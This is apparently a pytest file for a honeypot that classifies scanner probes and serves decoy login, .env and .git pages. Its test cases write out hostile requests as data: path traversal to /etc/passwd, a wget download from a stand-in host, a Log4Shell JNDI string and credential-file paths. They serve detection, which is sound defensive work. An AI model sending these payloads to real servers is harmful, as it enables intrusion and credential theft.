import re
from email.utils import parsedate_to_datetime
from pathlib import Path
from urllib.parse import quote

import pytest

from honeytrap.decoys import (
    BAD_REQUEST,
    ENV,
    GIT_CONFIG,
    LOGIN,
    LOGIN_FAILED,
    NOT_ALLOWED,
    NOT_FOUND,
    PAGES,
    PROBES,
    answer_for,
    classify,
)
from honeytrap.httptrap import PASSWORD_FIELDS, USER_FIELDS

BAIT = "0123456789abcdef"
README = (Path(__file__).parents[1] / "README.md").read_text()
ALL_ANSWERS = [*PAGES.values(), LOGIN_FAILED, NOT_FOUND, NOT_ALLOWED, BAD_REQUEST]


# --- what the request wants


@pytest.mark.parametrize(
    ("target", "kind"),
    [
        ("/", "home"),
        ("/?utm=1", "home"),
        ("/index.html", "other"),
        ("/.env", "env"),
        ("/api/.env.production", "env"),
        ("/.%65nv", "env"),
        ("/.ENV", "env"),
        ("/.git/index", "git"),
        ("/wp-config.php.bak", "secrets"),  # not only a backup, and not only WordPress
        ("/.aws/credentials", "secrets"),
        ("/blog/wp-login.php", "wordpress"),
        ("/shop.sql", "backup"),
        ("/PMA/index.php", "database"),
        ("/manager/html", "tomcat"),
        ("/HNAP1/", "router"),
        ("/actuator/health", "server"),
        ("/favicon.ico", "crawler"),
        ("/user/login?next=/", "login"),
        ("/?file=../../../etc/passwd", "traversal"),
        ("/cgi-bin/.%2e/.%2e/bin/sh", "traversal"),
        ("/icons/.%%32%65/x", "traversal"),  # CVE-2021-42013: a dot that is encoded twice
        ("/..%5c..%5cwindows/win.ini", "traversal"),
        ("/vendor/phpunit/src/Util/PHP/eval-stdin.php", "exploit"),
        ("/shell?cd /tmp; wget http://192.0.2.9/x", "exploit"),
        ("/?x=${jndi:ldap://192.0.2.9/a}", "exploit"),
        ("http://example.com/", "proxy"),
        ("HTTPS://example.com/", "proxy"),
        ("*", "malformed"),
        (".env", "malformed"),
        ("sip:nm SIP/2.0", "malformed"),
    ],
)
def test_what_a_request_wants(target, kind):
    assert classify("GET", target) == kind


def test_connect_is_for_a_proxy():
    assert classify("CONNECT", "example.com:443") == "proxy"


def test_every_word_in_the_table_can_be_found():
    # A word with a big letter would never match, and a line above can hide a line below.
    for kind, words in PROBES:
        for word in words:
            assert classify("GET", "/" + quote(word.lstrip("/"), safe="/")) == kind, word


def test_the_readme_explains_every_kind():
    kinds = {kind for kind, _ in PROBES} | {"home", "other", "proxy", "malformed"}
    table = re.search(r"\| `kind` \|.*?\n\n", README, re.DOTALL)[0]
    rows = re.findall(r"^\| `([a-z]+)` \| (.*)", table, re.MULTILINE)
    assert {kind for kind, _ in rows} == kinds | {"kind"}
    for kind, examples in rows:
        for target in re.findall(r"`(/.+?)`", examples):
            if kind != "malformed":  # "GET without a /" is not an example
                assert classify("GET", target) == kind, target


# --- the answer


@pytest.mark.parametrize(
    ("method", "target", "answer"),
    [
        ("GET", "/", LOGIN),
        ("GET", "/?a=b", LOGIN),
        ("GET", "//", LOGIN),
        ("GET", "/admin/", LOGIN),
        ("HEAD", "/login", LOGIN),
        ("POST", "/login", LOGIN_FAILED),
        ("POST", "/wp-login.php?x", LOGIN_FAILED),
        ("GET", "/.env", ENV),
        ("POST", "/.env", ENV),
        ("GET", "/%2Eenv", ENV),
        ("GET", "/.git/config", GIT_CONFIG),
        # Only what exists. With a login page at every address, nobody believes the server.
        ("GET", "/.ENV", NOT_FOUND),
        ("GET", "/api/.env", NOT_FOUND),
        ("GET", "/x/../.env", NOT_FOUND),
        ("GET", "/admin/admin.php", NOT_FOUND),
        ("GET", "/.git/index", NOT_FOUND),
        ("POST", "/cgi-bin/.%2e/.%2e/bin/sh", NOT_FOUND),
        ("POST", "/user/login", NOT_FOUND),
        ("PUT", "/shell.jsp", NOT_ALLOWED),
        ("DELETE", "/", NOT_ALLOWED),
        ("CONNECT", "example.com:443", BAD_REQUEST),
        ("GET", "http://example.com/", BAD_REQUEST),
        ("OPTIONS", "*", BAD_REQUEST),
    ],
)
def test_which_answer_a_request_gets(method, target, answer):
    assert answer_for(method, target) is answer


@pytest.mark.parametrize(
    ("method", "target", "status", "content_type", "piece"),
    [
        ("GET", "/", "200 OK", "text/html", "<h1>Sign in</h1>"),
        ("GET", "/phpmyadmin/", "200 OK", "text/html", "<h1>Sign in</h1>"),
        ("POST", "/admin", "403 Forbidden", "text/html", "<p>Wrong user name or password.</p>"),
        ("GET", "/manager/html", "401 Unauthorized", "text/html", "<h1>401 Unauthorized</h1>"),
        ("GET", "/robots.txt", "200 OK", "text/plain", "User-agent: *\nDisallow: /\n"),
        ("GET", "/.git/HEAD", "200 OK", "text/plain", "ref: refs/heads/main\n"),
        ("GET", "/.git/config", "200 OK", "text/plain", "[core]\n"),
        ("GET", "/.env", "200 OK", "text/plain", "APP_ENV=production\n"),
        ("GET", "/x", "404 Not Found", "text/html", "<title>404 Not Found</title>"),
        ("PUT", "/x", "405 Method Not Allowed", "text/html", "<h1>405 Method Not Allowed</h1>"),
        ("GET", "x", "400 Bad Request", "text/html", "<hr><center>nginx</center>"),
    ],
)
def test_what_the_client_sees(method, target, status, content_type, piece):
    answer = answer_for(method, target).encode(BAIT).decode()
    assert answer.startswith(f"HTTP/1.1 {status}\r\n")
    assert f"\r\nContent-Type: {content_type}\r\n" in answer
    assert piece in answer


def test_the_trap_understands_its_own_form():
    # The names of the fields are in the page and in find_login(). They must be the same.
    assert '<form method="post">' in LOGIN.body
    user, password = re.findall(r'<input name="(\w+)"', LOGIN.body)
    assert user in USER_FIELDS
    assert password in PASSWORD_FIELDS


def test_the_readme_has_all_pages():
    documented = re.search(r"These pages exist: (.*?)\. ", README, re.DOTALL)[1]
    assert set(re.findall(r"`([^`]+)`", documented)) == set(PAGES)


@pytest.mark.parametrize("answer", ALL_ANSWERS)
def test_every_answer_is_valid_http(answer):
    head, _, body = answer.encode(BAIT).partition(b"\r\n\r\n")
    status, *lines = head.decode("ascii").split("\r\n")
    headers = dict(line.split(": ", 1) for line in lines)
    assert re.fullmatch(rf"HTTP/1\.1 {answer.status} [A-Z][A-Za-z ]+", status)
    assert int(headers["Content-Length"]) == len(body) > 0
    assert headers["Connection"] == "close"
    assert headers["Server"] == "nginx"
    assert headers["Date"].endswith(" GMT")
    assert parsedate_to_datetime(headers["Date"]).year >= 2026
    assert ("WWW-Authenticate" in headers) is (answer.status == 401)
    assert b"{" not in body  # no place for a value was forgotten
    assert answer.encode(BAIT, with_body=False) == head + b"\r\n\r\n"


def test_only_the_env_file_has_the_bait():
    with_bait = [answer for answer in ALL_ANSWERS if BAIT.encode() in answer.encode(BAIT)]
    assert with_bait == [ENV]
    assert ENV.encode(BAIT).endswith(b"\nDB_PASSWORD=" + BAIT.encode() + b"\n")


def test_search_engines_do_not_list_the_login_page():
    # A real person who finds it could try a real password.
    for page in (LOGIN, LOGIN_FAILED):
        assert '<meta name="robots" content="noindex">' in page.body
    assert ("Wrong user name" in LOGIN_FAILED.body, "Wrong" in LOGIN.body) == (True, False)
